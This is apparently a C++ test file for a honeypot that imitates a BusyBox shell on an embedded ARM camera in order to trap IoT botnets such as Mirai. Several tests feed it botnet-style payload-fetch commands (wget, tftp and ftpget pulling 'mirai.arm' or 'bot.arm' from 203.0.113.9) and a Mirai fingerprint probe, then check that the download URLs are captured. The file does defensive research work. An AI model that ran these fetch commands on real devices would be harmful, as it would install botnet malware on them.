// The BusyBox persona: the command set a Telnet session gets, and the two
// shell details an IoT botnet fingerprints a device by, the prompt and the
// message an unknown command gives.

#include <arapuca/ssh/shell.hpp>
#include <arapuca/ssh/vfs.hpp>
#include <arapuca/telnet/busybox.hpp>

#include <gtest/gtest.h>

#include <string>

namespace {

using arapuca::ssh::Persona;
using arapuca::ssh::Shell;
using arapuca::ssh::ShellContext;

Shell make_shell() {
    static const auto kRegistry = arapuca::telnet::busybox_registry();
    ShellContext context;
    context.persona = Persona::Busybox;
    context.cwd = "/";
    context.hostname = "LocalHost";
    context.vfs =
        arapuca::ssh::Vfs::from_file(std::string(ARAPUCA_CONFIG_DIR) + "/telnet_filesystem.yaml");
    return {kRegistry, std::move(context)};
}

TEST(BusyboxShell, PromptIsBusyboxNotBash) {
    const Shell shell = make_shell();
    EXPECT_EQ(shell.prompt(), "/ # ");
}

TEST(BusyboxShell, UnknownCommandSaysNotFoundNotBash) {
    Shell shell = make_shell();
    const auto result = shell.execute("definitely-not-a-command");
    EXPECT_NE(result.output.find("not found"), std::string::npos);
    EXPECT_EQ(result.output.find("bash"), std::string::npos);
}

TEST(BusyboxShell, BusyboxAppletProbeIsTheMiraiFingerprint) {
    Shell shell = make_shell();
    // Mirai sends a random token and reads back "<token>: applet not found".
    const auto result = shell.execute("/bin/busybox ECCHI");
    EXPECT_NE(result.output.find("ECCHI: applet not found"), std::string::npos);
}

TEST(BusyboxShell, UnameReportsAnEmbeddedArm) {
    Shell shell = make_shell();
    const auto result = shell.execute("uname -a");
    EXPECT_NE(result.output.find("armv5tejl"), std::string::npos);
    EXPECT_EQ(result.output.find("Ubuntu"), std::string::npos);
    EXPECT_EQ(shell.execute("uname -m").output, "armv5tejl\n");
    EXPECT_EQ(shell.execute("uname -r").output, "3.4.35\n");
    const auto hostname = shell.execute("hostname").output;
    EXPECT_EQ(shell.execute("uname -mn").output,
              hostname.substr(0, hostname.size() - 1) + " armv5tejl\n");
    EXPECT_NE(shell.execute("uname -z").status, 0);
}

TEST(BusyboxShell, BannerHelpListsSimulatedBuiltins) {
    Shell shell = make_shell();
    const auto result = shell.execute("help");
    EXPECT_EQ(result.status, 0);
    // ash 1.19's own table, not a short list of a few names.
    EXPECT_NE(result.output.find("\t. : [ [[ alias bg break cd chdir command"), std::string::npos);
}

TEST(BusyboxShell, WgetUrlIsCapturedForTheEngine) {
    Shell shell = make_shell();
    const auto result = shell.execute("wget http://203.0.113.9/arm7");
    ASSERT_EQ(result.urls.size(), 1U);
    EXPECT_EQ(result.urls.front(), "http://203.0.113.9/arm7");
}

TEST(BusyboxShell, TftpHostAndFileBecomeACaptureUrl) {
    Shell shell = make_shell();
    // tftp carries no scheme in its arguments; the handler builds the URL.
    const auto result = shell.execute("tftp -r mirai.arm -g 203.0.113.9");
    ASSERT_EQ(result.urls.size(), 1U);
    EXPECT_EQ(result.urls.front(), "tftp://203.0.113.9/mirai.arm");
}

TEST(BusyboxShell, TftpOptionValuesAreNotTheHost) {
    Shell shell = make_shell();
    // -l names the local file and a trailing operand is the port: neither is
    // the server.
    const auto result = shell.execute("cd /tmp; tftp -g -l x.bin -r mirai.arm 203.0.113.9 69");
    ASSERT_EQ(result.urls.size(), 1U);
    EXPECT_EQ(result.urls.front(), "tftp://203.0.113.9/mirai.arm");
    EXPECT_EQ(shell.execute("ls x.bin").status, 0);
}

TEST(BusyboxShell, FtpgetCredentialsAreNotTheHost) {
    Shell shell = make_shell();
    const auto result = shell.execute("cd /tmp; ftpget -u anon -p x 203.0.113.9 bot /pub/bot.arm");
    ASSERT_EQ(result.urls.size(), 1U);
    EXPECT_EQ(result.urls.front(), "ftp://203.0.113.9//pub/bot.arm");
    EXPECT_EQ(shell.execute("ls bot").status, 0);
    const auto short_form = shell.execute("ftpget 203.0.113.9 /pub/b2.arm");
    ASSERT_EQ(short_form.urls.size(), 1U);
    EXPECT_EQ(shell.execute("ls b2.arm").status, 0);
}

TEST(BusyboxShell, MenuWordsAreNotFound) {
    Shell shell = make_shell();
    // A bot sends these to leave a router's menu. The camera has no menu and
    // no such files: its ash says "not found", and a silent success would be
    // a tell.
    for (const char* command : {"enable", "system", "shell", "linuxshell"}) {
        const auto result = shell.execute(command);
        EXPECT_EQ(result.output, std::string("-sh: ") + command + ": not found\n") << command;
        EXPECT_EQ(result.status, 127) << command;
    }
}

TEST(BusyboxShell, BashPersonaIsUnchanged) {
    // The persona field defaults to Bash, and the SSH shell must keep its
    // user@host prompt and its "command not found".
    const auto registry = arapuca::ssh::CommandRegistry::standard();
    ShellContext context;
    context.username = "root";
    context.hostname = "srv-web-03";
    Shell shell(registry, std::move(context));
    EXPECT_EQ(shell.prompt(), "root@srv-web-03:~# ");
    const auto result = shell.execute("nope");
    EXPECT_NE(result.output.find("command not found"), std::string::npos);
}

}  // namespace
